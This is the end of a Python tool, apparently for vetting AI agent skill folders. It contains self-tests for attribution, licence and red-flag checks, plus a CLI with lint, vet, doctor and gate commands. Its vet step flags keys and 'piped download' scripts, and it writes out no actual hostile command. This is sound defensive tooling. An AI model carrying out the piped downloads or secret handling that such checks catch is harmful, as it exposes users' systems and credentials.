        expect("gate adapted skill without attribution file", has(proof(vet_ok, "adapt1"), "attribution.md"), True)
        ad = tmp / "gate" / "adapt2" / "references"
        ad.mkdir(parents=True)
        (ad / "attribution.md").write_text("# Attribution\nSource: https://example.invalid/x\nCommit: abc1234\nLicence: MIT\nAdapted: 2026-11-28\n")
        expect("gate adapted skill with attribution and vet", proof(vet_ok, "adapt2"), [])
        ad3 = tmp / "gate" / "adapt3" / "references"
        ad3.mkdir(parents=True)
        (ad3 / "attribution.md").write_text((ad / "attribution.md").read_text())
        expect("gate attribution file but no vet section", has(proof(GOOD_PROOF, "adapt3"), "Vet:"), True)
        expect("gate licence stop is not a pass", has(proof(vet_ok.replace("MIT, pass", "GPL-3.0, stop"), "adapt4"), "Vet:"), True)
        for n, bad in enumerate(("GPL-3.0, stop, not yet approved by the owner", "GPL-3.0, stop, approved by the owner",
                                 "GPL-3.0, stop, not approved by the owner, pass", "MIT, pass\nLicence: GPL-3.0, stop")):
            ad5 = tmp / "gate" / f"adapt5{n}" / "references"
            ad5.mkdir(parents=True)
            (ad5 / "attribution.md").write_text((ad / "attribution.md").read_text())
            expect(f"gate licence line '{bad}'", has(proof(vet_ok.replace("MIT, pass", bad), f"adapt5{n}"), "Vet:"), True)
        ad6 = tmp / "gate" / "adapt6" / "references"
        ad6.mkdir(parents=True)
        (ad6 / "attribution.md").write_text((ad / "attribution.md").read_text())
        expect("gate a kept red flag", has(proof(vet_ok.replace("none in the kept parts; scripts/setup.sh dropped (piped download)", "scripts/setup.sh kept (piped download)"), "adapt6"), "Red flags"), True)
        expect("gate a kept red flag after the right opening", has(proof(vet_ok.replace("; scripts/setup.sh dropped (piped download)", " except setup.sh:2, a piped download, which is kept"), "adapt6"), "Red flags"), True)
        srcline = tmp / "gate" / "adapt7"
        srcline.mkdir(parents=True)
        (srcline / "SKILL.md").write_text("---\nname: x\ndescription: Use when asked.\n---\nSteps.\n\nSource: example/repo, skill weekly, adapted 2026-11-28.\n")
        expect("gate a Source line marks the skill as adapted", has(proof(GOOD_PROOF, "adapt7"), "Vet:"), True)
        expect("gate stop approved with a date", proof(vet_ok.replace("MIT, pass", "GPL-3.0, stop, approved by the owner 2026-11-28"), "adapt2"), [])
        expect("gate honest vet wording", proof(vet_ok.replace("MIT, pass", "not recognised (custom), stop, approved by the owner 2026-11-28").replace("; scripts/setup.sh dropped (piped download)", ": dropped install.sh:3, which was kept out of the copy"), "adapt2"), [])
        (ad / "attribution.md").write_text("# Attribution\nSource: <link or path of the original SKILL.md>\nCommit: abc1234\nLicence: MIT\nAdapted: 2026-11-28\n")
        expect("gate attribution with an unfilled slot", has(proof(vet_ok, "adapt2"), "Source:"), True)

        import contextlib, io
        with contextlib.redirect_stdout(io.StringIO()):
            codes = (main(["lint", str(good)]), main(["lint", str(tmp / "b" / "stale")]), main(["lint", str(tmp / "nope")]),
                     main(["vet", str(clean)]), main(["gate", str(good)]), main(["doctor", str(d)]),
                     main(["doctor", str(d), "--strict"]), main(["doctor", str(tmp / "nope")]), main([]))
        expect("exit codes through main()", codes, (0, 1, 2, 0, 1, 0, 1, 2, 2))

    for f in fails:
        print("FAIL " + f)
    print(f"self-test: {count - len(fails)} of {count} checks passed")
    return 1 if fails else 0


def _crlf(d):
    f = d / "SKILL.md"
    f.write_bytes(f.read_bytes().replace(b"\n", b"\r\n"))
    return d


def _plain(d):
    d.mkdir(parents=True)
    (d / "SKILL.md").write_text("# no frontmatter\n")
    return d


def main(argv=None):
    ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("--self-test", action="store_true")
    sub = ap.add_subparsers(dest="cmd")
    p = sub.add_parser("lint"); p.add_argument("skill"); p.add_argument("--max-lines", type=int, default=500)
    p = sub.add_parser("vet"); p.add_argument("folder"); p.add_argument("--own", action="store_true")
    p = sub.add_parser("doctor"); p.add_argument("roots", nargs="+")
    p.add_argument("--threshold", type=float, default=0.5); p.add_argument("--strict", action="store_true")
    p = sub.add_parser("gate"); p.add_argument("skill")
    a = ap.parse_args(argv)
    if a.self_test:
        return self_test()
    if a.cmd in ("lint", "vet", "gate") and not Path(getattr(a, "skill", None) or a.folder).is_dir():
        print(f"not a folder: {getattr(a, 'skill', None) or a.folder}")
        return 2
    if a.cmd == "doctor" and not all(Path(r).is_dir() for r in a.roots):
        print("not a folder: " + ", ".join(r for r in a.roots if not Path(r).is_dir()))
        return 2
    if a.cmd == "lint":
        problems = lint(a.skill, a.max_lines)
    elif a.cmd == "gate":
        problems = gate(a.skill)
    elif a.cmd == "vet":
        lines, failed = vet(a.folder, a.own)
        print("\n".join(lines))
        print("vet: FAIL (a key, a piped download or the licence)" if failed
              else "vet: nothing fails by pattern. Read every hit above in its file, then the ten red flags")
        return 1 if failed else 0
    elif a.cmd == "doctor":
        problems, n = doctor(a.roots, a.threshold)
        print("\n".join(problems) or "no finding")
        print(f"doctor: {n} skills, {len(problems)} finding(s)")
        return 1 if problems and a.strict else 0
    else:
        ap.print_usage()
        return 2
    print("\n".join(problems) if problems else f"{a.cmd}: ok")
    return 1 if problems else 0


if __name__ == "__main__":
    sys.exit(main())
